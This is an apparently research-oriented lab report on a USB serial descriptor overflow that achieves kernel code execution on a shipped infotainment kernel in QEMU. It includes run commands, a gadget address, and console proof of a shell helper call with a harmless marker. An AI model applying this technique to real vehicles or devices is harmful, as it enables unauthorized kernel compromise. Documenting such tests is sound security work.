# usb-overflow-emu — USB serial overflow executed by the SHIPPED kernel in QEMU (T-EXPLOIT-1 runtime PASS)

**Date:** 2026-11-27 · **Host:** 5-vCPU Debian-13 sandbox, TCG
**Emulator:** QEMU 7.2.0 built from the Debian orig tarball with the
`usb-nac-overflow` device model (`emulator-rt/qemu-usb-overflow/dev-nac-usb-overflow.c`
compiled into `hw/usb/`), `snapshot=on`, rootfs `rootfs-sd.img` opened
read-only via QEMU snapshot. No firmware bytes were written; nothing was
run on or against a vehicle (`vehicle_tested=false, installable=false`).

## Commands (exact)

```sh
# QEMU build (deps extracted read-only under /tmp/q, meson/ninja via pip)
cd /tmp/qsrc/qemu-7.2.0   # qemu_7.2+dfsg.orig.tar.xz from deb.debian.org
cp emulator-rt/qemu-usb-overflow/dev-nac-usb-overflow.c hw/usb/
# (hw/usb/meson.build: 'dev-nac-usb-overflow.c' added to the CONFIG_USB list)
./configure --target-list=arm-softmmu ... && ninja -C build qemu-system-arm

# blob (marker preset, shipped-kernel UMH address 0x8003e7c0)
python3 tools/gen_usb_overflow_blob.py marker /tmp/nac-ovf-marker.bin
#   preset=marker bytes=518 cfg_total=496 ldr_pc_off=0x180 helper=0x8003e7c0
#   cmd='echo NAC_USB_OVERFLOW_RAN>/dev/console'
#   SHA-256 b82944494ac9f25c10aab5fa24ac187e12df65ba2c58f1f51631af656a5c672c

# run
NAC_QEMU=/tmp/qsrc/qemu-7.2.0/build/qemu-system-arm \
python3 tools/usb_overflow_run.py --blob /tmp/nac-ovf-marker.bin \
    --bus usb-bus.3 --log /tmp/nac-usb-overflow.log
```

`tools/usb_overflow_run.py` boots `sabrelite` with the stock initramfs
(`init=/bin/sh`, `root=/dev/mmcblk3 rootwait`, snapshot=on), the device
attached as `-device usb-nac-overflow,blob=...,speed=high,bus=usb-bus.3`
(chipidea ports are HS-only), then insmods the SHIPPED modules
`/lib/modules/<kver>/kernel/drivers/usb/serial/{usbserial,pl2303}.ko`.

## Observed console (verbatim, `console.log`)

```
[   42.438109] usb usb3: adding 3-0:1.0 (config #1, interface 0)
[   42.787969] hub 3-0:1.0: 1 port detected
[   48.303120] usb 3-1: configuration #1 chosen from 1 choice
[   48.461866] usb 3-1: adding 3-1:1.0 (config #1, interface 0)
[   48.695554] usbdiag_conti 3-1:1.0: usb_probe_interface - got id
...
[  541.924717] usbcore: registered new interface driver pl2303
[  542.059202] usbserial: USB Serial support registered for pl2303
[  542.162743] pl2303 3-1:1.0: usb_probe_interface
[  542.250861] pl2303 3-1:1.0: usb_probe_interface - got id
[  542.376024] pl2303 3-1:1.0: PL-2303 hack: descriptors matched but endpoints did not
NAC_USB_OVERFLOW_RAN
```

`USB-OVERFLOW-RAN marker observed on /dev/console` (driver exit 0).

## What this proves (observation → conclusion)

- The QEMU device model served the crafted 496-byte config descriptor
  (26 bulk-IN endpoints + trailing 252-byte `extra` blob) verbatim; the
  SHIPPED guest kernel parsed it and chose configuration #1.
- After the shipped `pl2303.ko` bound, `usb_serial_probe()` ran on the
  crafted interface; its documented "PL-2303 hack" line printed (the
  `num_bulk_out==0` early-return path), and the probe returned through
  the hijacked LR into the `extra` blob, which called
  `call_usermodehelper("/bin/sh", ["sh","-c","echo NAC_USB_OVERFLOW_RAN>/dev/console"], ...)`
  — the `NAC_USB_OVERFLOW_RAN` line is the guest script's own output on the
  guest console. **Guest-kernel code execution inside the emulator,
  via the shipped usb-serial stack, without touching any firmware byte.**
- Per project rules this is emulator-only evidence: no vehicle, no
  flashable artifact, marker guest script only (no passwd/telnet/splash CMD).

## Device-model fixes made during bring-up (all committed)

- `gchar`-signedness bug in wTotalLength parsing (masked with `(uint8_t)`).
- `udev->config` is a `const USBDescConfig *` on QEMU ≥ 7 (assignment
  dropped; raw device has no desc).
- `class_init` signature `(ObjectClass *, void *)`.
- `speed` property (`high|full`): chipidea ports are HS-only; a real
  PL2303 is full-speed, so `full` remains available for other hosts.

## Files

- `console.log` — full serial console of the run (grep chain above).
- `driver.log` — the `usb_overflow_run.py` driver output (exit 0).
- `blob-marker.bin` — the exact blob served (SHA-256 pinned above).

## Second consecutive run (reproducibility)

`console-run2.log`: same lane, same blob, marker observed again
(`pl2303 3-1:1.0: PL-2303 hack: descriptors matched but endpoints did not`
→ `NAC_USB_OVERFLOW_RAN`). 2/2 runtime PASS.
